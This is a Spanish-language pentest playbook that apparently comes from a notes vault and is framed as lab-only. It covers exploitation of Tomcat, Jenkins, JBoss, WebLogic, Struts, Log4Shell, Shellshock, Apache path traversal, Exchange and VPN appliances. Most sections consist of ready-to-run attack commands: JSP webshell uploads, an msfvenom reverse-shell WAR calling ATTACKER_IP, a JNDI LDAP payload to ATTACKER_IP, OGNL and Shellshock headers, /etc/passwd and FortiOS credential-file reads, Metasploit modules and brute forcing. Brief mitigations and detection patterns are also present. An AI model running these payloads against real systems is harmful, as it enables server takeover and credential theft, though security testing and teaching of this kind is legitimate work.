---
tags: [pentest, web, tomcat, struts, log4shell, exchange, cve, exploitation]
---

# 05 - Web, Servidores y Aplicaciones

Playbooks de middleware y appliances en **laboratorio autorizado**. Antes de explotar: identificartechnology con `whatweb`, `curl -I` y `nuclei`.

---

## Recon web rápido

```sh
whatweb -v http://TARGET/
curl -sI http://TARGET/
nuclei -u http://TARGET/ -t cves/ -t vulnerabilities/ -t exposed-panels/ -severity medium,high,critical
ffuf -u http://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,403
```

---

## Apache Tomcat (8080)

### CVE-2017-12615 — `PUT` JSP upload
- **Versiones:** 7.0.0–7.0.79, 8.0.x, 9.0.0.M1–M27 con `readonly=false` en `web.xml`
- **Detección:**
```sh
curl -i -X PUT --data-binary 'test' 'http://TARGET:8080/test.jsp/'
# 201 Created → vulnerable
```
- **Explotación (lab):**
```sh
# Subir JSP minimal (quien lee esto ya sabe qué es un webshell; usar labs propios)
curl -i -X PUT --data-binary @shell.jsp 'http://TARGET:8080/shell.jsp/'
curl 'http://TARGET:8080/shell.jsp?cmd=id'
```
```msf
use exploit/multi/http/tomcat_jsp_upload_bypass
set RHOSTS TARGET
set RPORT 8080
run
```
- **Mitigación:** `readonly=true` (por defecto), actualizar Tomcat ≥ 9.0.1, quitar `DefaultServlet` writable.

### Tomcat Manager / Host Manager con credenciales débiles
```sh
curl -i -u tomcat:s3cret http://TARGET:8080/manager/html
curl -i -u tomcat:s3cret http://TARGET:8080/host-manager/html
hydra -L users.txt -P pass.txt http-get://TARGET:8080/manager/html
```
- **Deploy WAR (lab autorizado):**
```sh
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f war -o shell.war
curl -i -u tomcat:s3cret --upload-file shell.war 'http://TARGET:8080/manager/text/deploy?path=/lab&update=true'
curl 'http://TARGET:8080/lab/'
```
- **Mitigación:** credenciales fuertes en `tomcat-users.xml`, restringir `/manager/*` a localhost/VPN, `RemoteAddrValve`.

---

## Jenkins (8080)

- **Config insegura clásica:** "/manage" sin autenticar → **Groovy Script Console** = RCE directo.
```sh
curl -i http://TARGET:8080/script
curl -i http://TARGET:8080/api/json?pretty=true
curl -i http://TARGET:8080/credentials/store/system/domain/_/
```
- **Explotación (lab):** en `/script` ejecutar Groovy:
```groovy
println "id".execute().text
```
```msf
use exploit/multi/http/jenkins_script_console
set RHOSTS TARGET
set RPORT 8080
run
```
- **CVE-2024-23897 (Jenkins < 2.442 / LTS < 2.426.3):** `cli` `args` file-read → Arbitrary File Read → RCE en algunas configuraciones.
- **Mitigación:** habilitar seguridad + RBAC, actualizar, no exponer 8080, deshabilitar CLI remota.

---

## JBoss / WildFly (8080, 9990, 1090)

```sh
curl -i http://TARGET:8080/jmx-console/
curl -i http://TARGET:8080/web-console/
curl -i http://TARGET:8080/invoker/JMXInvokerServlet
```
- **Vector (JBoss 4.x/5.x):** desplegar WAR vía `jmx-console` (`DeploymentService` → `deploy`) o `web-console` → shell JSP.
```msf
use exploit/multi/http/jboss_maindeployer
set RHOSTS TARGET
run
```
- **Mitigación:** eliminar `/jmx-console`, `/web-console` o proteger con auth fuerte; actualizar a WildFly soportado.

---

## Oracle WebLogic (7001)

### CVE-2017-10271 — XMLDecoder RCE
- **Versiones:** 10.3.6.0, 12.1.3.0, 12.2.1.0/1.1/1.2
- **Endpoint:** `/wls-wsat/CoordinatorPortType` (POST SOAP con payload XMLDecoder)
```sh
curl -i http://TARGET:7001/wls-wsat/CoordinatorPortType
```
```msf
use exploit/multi/http/wls_wsat_xml_decoder
set RHOSTS TARGET
set RPORT 7001
run
```
### CVE-2023-21839 — IIOP/T3 RCE
- **Versiones:** 12.2.1.3.0, 12.2.1.4.0, 14.1.1.0.0
```msf
use exploit/multi/misc/weblogic_deserialize_asyncresponseservice  # u otro módulo según versión
```
- **Mitigación:** aplicar CPU/PSU de Oracle, restringir T3/IIOP, deshabilitar `wls-wsat` si no se usa.

---

## Apache Struts (80/443)

### CVE-2017-5638 — OGNL en `Content-Type`
- **Versiones:** 2.3.5–2.3.31, 2.5–2.5.10
- **Detección:**
```sh
nmap -p80 --script http-vuln-cve2017-5638 TARGET
curl -i -H "Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test','vuln')}" http://TARGET/
```
- **Explotación (lab):**
```msf
use exploit/multi/http/struts2_content_type_ognl
set RHOSTS TARGET
set TARGETURI /
run
```
- **CVE-2018-11776:** OGNL en parámetros `namespace` (2.3–2.5.16).
- **Mitigación:** actualizar a Struts ≥ 2.5.26/6.x, WAF solo como capa adicional.

---

## Spring Framework (Spring4Shell) — CVE-2022-22965

- **Versiones:** Spring Framework < 5.3.18 / < 5.2.20, **solo con Tomcat como contenedor**, JDK ≥ 9, WAR desplegado
- **Detección:** parámetros `class.module.classLoader.*` reflejados o `nuclei -t cves/2022/CVE-2022-22965.yaml`
- **Vector:** data binding modifica `classLoader.resources.context` y escribe un JSP en el webroot.
- **Mitigación:** actualizar Spring / Tomcat, añadir `denyDataBinder` de `class.*`, `*.class.*`.

---

## Apache HTTPD

### CVE-2021-41773 / CVE-2021-42013 — Path traversal (+ RCE si `mod_cgi`)
- **Versiones:** **2.4.49** (41773) y **2.4.50** (42013) con `Require all granted`
```sh
curl -i --path-as-is 'http://TARGET/cgi-bin/../../../../etc/passwd'
curl -i --path-as-is 'http://TARGET/cgi-bin/%2e%2e/%2e%2e/%2e%2e/etc/passwd'
# Si mod_cgi activo: %2e%2e/.../bin/sh como CGI → RCE
```
```msf
use exploit/multi/http/apache_normalize_path_rce
```

### Shellshock — CVE-2014-6271 / 7169
- **Precondición:** CGI que invoca `bash` (Apache `mod_cgi` / `mod_cgid`)
```sh
curl -i -A '() { :; }; echo VULNERABLE' http://TARGET/cgi-bin/status
curl -i -H 'User-Agent: () { :; }; /bin/bash -c "id"' http://TARGET/cgi-bin/status
```
```msf
use exploit/multi/http/apache_mod_cgi_bash_env_exec
```

---

## Log4Shell — CVE-2021-44228 (y CVE-2021-45046)

- **Versiones:** Log4j2 **2.0-beta9 – 2.14.1** (CVE-45046: hasta 2.15.0)
- **Puertos:** cualquier aplicación HTTP/JNDI (80/443/8080/etc.)
- **Detección pasiva (lab):**
```sh
curl -i -H 'X-Api-Version: ${jndi:ldap://COLLABORATOR/a}' http://TARGET/
nuclei -u http://TARGET -t cves/2021/CVE-2021-44228.yaml
```
- **Explotación (lab):** montar `JNDIExploit` / `marchsec` + LDAPReferral → carga de clase Java → RCE.
```sh
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i ATTACKER_IP
curl -H 'User-Agent: ${jndi:ldap://ATTACKER_IP:1389/Basic/Command/Base64/REDACTED}' http://TARGET/
```
- **Mitigación:** actualizar Log4j ≥ 2.17.1, `log4j2.formatMsgNoLookups=true` (solo temporal), egress filtering LDAP/RMI.

---

## PHP-FPM — CVE-2019-11043

- **Versiones:** PHP 7.x < 7.4.8, 8.x < 8.0.13 con nginx `fastcgi_split_path_info` y `try_files $uri =404`
- **Explotación (lab):** `php-fpm-underflow-exploit` (Go) contra `/index.php/...` → RCE vía `FPM` env.
- **Mitigación:** actualizar PHP, corregir configuración de `fastcgi_split_path_info`.

---

## Microsoft Exchange (443)

### ProxyLogon — CVE-2021-26855 (+ 26857/26858/27065)
- **Versiones:** Exchange Server 2013/2016/2019 pre-March 2021
- **Vector:** SSRF vía cookie `X-BEResource` al backend Exchange → escalada a RCE escribiendo un webshell en OWA.
```msf
use exploit/windows/http/exchange_proxylogon_rce
```
### ProxyShell — CVE-2021-34473 / 34523 / 31207
- **Vector:** `/autodiscover/autodiscover.json?@evil.com/...` → PS→Remoting → Microsoft.Exchange.OABGeneratorService → RCE como SYSTEM.
```msf
use exploit/windows/http/exchange_proxyshell_rce
```
- **Mitigación:** aplicar CU más reciente, deshabilitar legacy OAB/Autodiscover externo, WAF.

---

## appliances / CMS frecuentes en labs

| Producto | Puerto | CVE / vector | Verificación rápida |
|---|---|---|---|
| Citrix ADC/Gateway | 443 | CVE-2019-19781 path traversal → RCE | `curl -k 'https://TARGET/vpns/../networkconfig.xml'` |
| FortiOS SSL-VPN | 443 | CVE-2018-13379 `/remote/fgt_lang` → credenciales | `curl -k 'https://TARGET/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'` |
| VMware vCenter | 443 | CVE-2021-21972 upload WAR `/ui/vropspluginui/rest/upload` | `curl -k https://TARGET/ui/vropspluginui/rest/upload` |
| Confluence | 8090 | CVE-2022-26134 OGNL en URI → RCE | `curl -i 'http://TARGET:8090/%24%7B%...@java.lang.Runtime...%7D/'` |
| WordPress | 80/443 | XML-RPC brute + CVEs de plugins/themes | `wpscan --url http://TARGET/ -e vp,vt,u --api-token REDACTED` |
| Drupal | 80/443 | Drupalgeddon2 CVE-2018-7600 (7.x/8.x) | `curl -i -X POST ... 'form_id=user_register_form'` |
| nginx / PHP | 80 | config `fastcgi_param` / `alias` traversal | `ffuf` + `curl --path-as-is` |

---

## Mitigación general de web

- Inventario de versiones y **parcheo rápido de CVEs activamente explotados** (CISA KEV).
- No exponer paneles de administración (`/manager`, `/script`, `/admin`, `:15672`, `:9200`).
- WAF como defensa en profundidad, **nunca** como sustituto del parche.
- Egress filtering para bloquear JNDI/RMI/DNS exfiltración.
- Logs centralizados + detección de `Content-Type: %{`, `${jndi:`, `() { :; };`.

Ver [[25-SERVICIOS-VULNERABLES/01 - Tabla Maestra|Tabla Maestra]] y [[24-COMANDS/05 - Recon y Enumeracion|Recon y Enumeración]].
